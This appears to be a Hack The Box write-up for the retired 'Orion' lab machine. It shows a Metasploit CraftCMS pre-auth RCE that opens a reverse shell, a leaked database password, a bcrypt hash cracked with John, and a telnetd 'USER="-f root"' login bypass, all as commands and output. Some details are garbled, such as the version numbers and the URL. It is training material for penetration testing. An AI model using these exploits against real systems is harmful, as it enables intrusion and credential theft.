---
title: Orion
date: '2026-10-06'
summary: A CraftCMS foothold, database credentials, password cracking, and a local
  Telnet privilege escalation.
tags:
- Web security
- CraftCMS
- Linux
platform: Hack The Box
os: Linux
status: retired
published: true
eligibility_source: https://labs.hackthebox.com/achievement/machine/2473840/945
---

------------------------------------------------------------------------

In this write-up, I demonstrate how I rooted the ORION machine on Hack The Box.

*Image 1 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/0*PQUz0-Eov-VP_hec.png)

## Enumeration

Performed an nmap scan.

``` bash
rustscan -a orion -- -sC -sV -T4 nmap.txt
```

rustscan is a modern portscanner written in Rust. It scans the ports withing seconds, then hands over the output (open ports) to Nmap through the `--` for further port enumeration. I did this because a full port enumeration takes long. With this results, I’m able to start enumerating the open ports as the full one runs.

**Output**

``` bash
┌──(root㉿cyb3rk1ng)-[~/htb_machines/orion]
└─# rustscan -a orion -- -sC -sV -T4 -oG nmap.txt
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
RustScan: Where '404 Not Found' meets '200 OK'.

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open 10.129.108.176:22
Open 10.129.108.176:80
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV -T4 -oG nmap.txt" on ip 10.129.108.176
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.99 ( https://nmap.org ) at 2026-10-02 15:18 +0200

<SNIP>

Host is up, received echo-reply ttl 63 (0.17s latency).
Scanned at 2026-10-02 15:18:57 CAT for 14s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBJ+m7rYl1vRtnm789pH3IRhxI4CNCANVj+N5kovboNzcw9vHsBwvPX3KYA3cxGbKiA0VqbKRpOHnpsMuHEXEVJc=
|   256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOtuEdoYxTohG80Bo6YCqSzUY9+qbnAFnhsk4yAZNqhM
80/tcp open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://orion.htb/
|_http-server-header: nginx/1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

<SNIP>
```

Open ports: 22, 80

**Web Enumeration (Port 80)**

Used gobuster for directory bruteforce.

``` bash
gobuster dir -u http///orion.htb -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt  
```

**Output**

![Orion screenshot 2](images/image-02.png)

Found two hidden directories; /admin/login & /assets

orion.htb/index.html — A static page on what the Orion Telecom is and the services they provide.

![Orion screenshot 3](images/image-03.png)

<http://orion.htb/assets> — A forbidden page

![Orion screenshot 4](images/image-04.png)

<http://orion.htb/admin/login>

![Orion screenshot 5](images/image-05.png)

On the login page, we find that the application is running on craftcms. More importantly, we find the version of the CMS listed at the bottom of the page as 5.6.16.

With a quick google search, we find that craftcms version 5.61.6 is vulnerable to CVE-2025–32432, a Pre-authentication Remote Code Execution. The bug lives in CraftCMS’s image-transform feature. That feature accepts a blob of JSON, and CraftCMS (via the Yii Framework) treats a JSON object with a class key as an instruction to build that PHP object. So instead of describing an image, the attacker describes an object they want the server to instantiate and run. That’s the whole trick, data from the framework helpfully turns into code.

I searched for available exploits on Metasploit and found one.

**Output**

![Orion screenshot 6](images/image-06.png)

``` bash
msf exploit(linux/http/craftcms_preauth_rce_cve_2025_32432) > run
[*] Started reverse TCP handler on 10.10.15.117:1234 
[!] AutoCheck is disabled, proceeding with exploitation
[*] Injecting stub & triggering payload...
[*] Command shell session 4 opened (10.10.15.117:1234 -> 10.129.108.176:56506) at 2026-10-02 16:46:51 +0200

shell
[*] Trying to find binary 'python' on the target machine
[-] python not found
[*] Trying to find binary 'python3' on the target machine
[*] Found python3 at /usr/bin/python3
[*] Using `python` to pop up an interactive shell
[*] Trying to find binary 'bash' on the target machine
[*] Found bash at /usr/bin/bash
shell
[*] Trying to find binary 'python' on the target machine
[-] python not found
[*] Trying to find binary 'python3' on the target machine
[-] python3 not found
[*] Trying to find binary 'script' on the target machine
[-] script not found
[*] Trying to find binary 'socat' on the target machine
[-] socat not found
[-] Can not pop up an interactive shell

www-data@orion:~/html/craft/web$ whoami
whoami
www-data
www-data@orion:~/html/craft/web$ 



www-data@orion:~/html/craft/web$ 
www-data@orion:~/html/craft/web$ 
www-data@orion:~/html/craft/web$ whoami
whoami
www-data
www-data@orion:~/html/craft/web$ uname -n
uname -n
orion
www-data@orion:~/html/craft/web$
```

The exploit landed me on a shell with user www-data. At this point, I transferred my privisec exploitation script (You might be wondering why at this point, I’m still learning too:), which displayed these logins to root user of MySQL database on the system.

![Orion screenshot 7](images/image-07.png)

Database Name: orion Database User: root Password: SuperSecureCraft123Pass!

### Enumerating MySQL Database

Found a users table, with a single user adam@orion.htb (admin) and a bcrypt password hash: 2y\$13e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS

**Series of commands**

``` bash
mysql -u root -pSuperSecureCraft123Pass!
use orion; //this is the database name
show tables;
select * from users
```

**Password Cracking**

Copied the hash into a file, hash.txt and cacked the password using JohnTheRipper

``` bash
john --wordlist=rockyou.txt hash.txt
```

**Output**

![Orion screenshot 8](images/image-08.png)

Password: darkangel

### SSH Access

Using the password obtained, together with the user, adam, found on the database, I gained ssh access and read the flag in the adam’s home directory.

![Orion screenshot 9](images/image-09.png)![Orion screenshot 10](images/image-10.png)

## Privilege Escalation

Amongst the things on my checklist for privilege escalation, is checking the services running inside the target machine, listening only on localhost, which happened to be a telnet service. These services are usually not visible from the outside, so Nmap cannot find them.

*Image 11 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*4WQF32-g2ZbK7sPk7gsUug.png)

Check the version of the telnetd service on the machine

*Image 12 is missing from the available files.* [Original image source](https://cdn-images-1.medium.com/max/800/1*qp8z7StCWo3EtKUJ7WcCaw.png)

The system was running inetutils version 2.7 which appeared to be vulnerable to CVE-2026–24061: <https://github.com/LucasPDiniz/CVE-2026-24061>.

This is an Authentication Bypass via Argument Injection. In this vulnerability, telnet passes a `USER` environment variable through to the `login` program and by smuggling in `-f root` you turn it into `login -f root.`

`-f` means, ‘trust this user and skipp the password. By running:

``` bash
USER="-f root" telnet -a 127.0.0.1
```

you get a root shell.

![Orion screenshot 13](images/image-13.png)![Orion screenshot 14](images/image-14.png)

And here we are, rooted the machine.

## Lessons Learnt

**Update Software & Services**

- Initial Enumeration disclosed that the CraftCMS service had a known vulnerability which we exploited to gain a foothold on the machine.
- Always ensure that services running on the machine are up-to-date. We escalated our privileges by checking the telnetd daemon running on the target machine against the CVE’s related to the service.

Happy Hacking!!!

Tagged in <a href="https://medium.com/tag/cybersecurity" class="p-tag">Cybersecurity</a>, <a href="https://medium.com/tag/htb" class="p-tag">Htb</a>, <a href="https://medium.com/tag/hackthebox-walkthrough" class="p-tag">Hackthebox Walkthrough</a>

By <a href="https://medium.com/@cyb3rk1ngg" class="p-author h-card">knjoroge</a> on [October 6, 2026](https://medium.com/p/178da1e4e97c).

<a href="https://medium.com/@cyb3rk1ngg/orion-htb-178da1e4e97c" class="p-canonical">Canonical link</a>

Exported from [Medium](https://medium.com) on November 26, 2026.
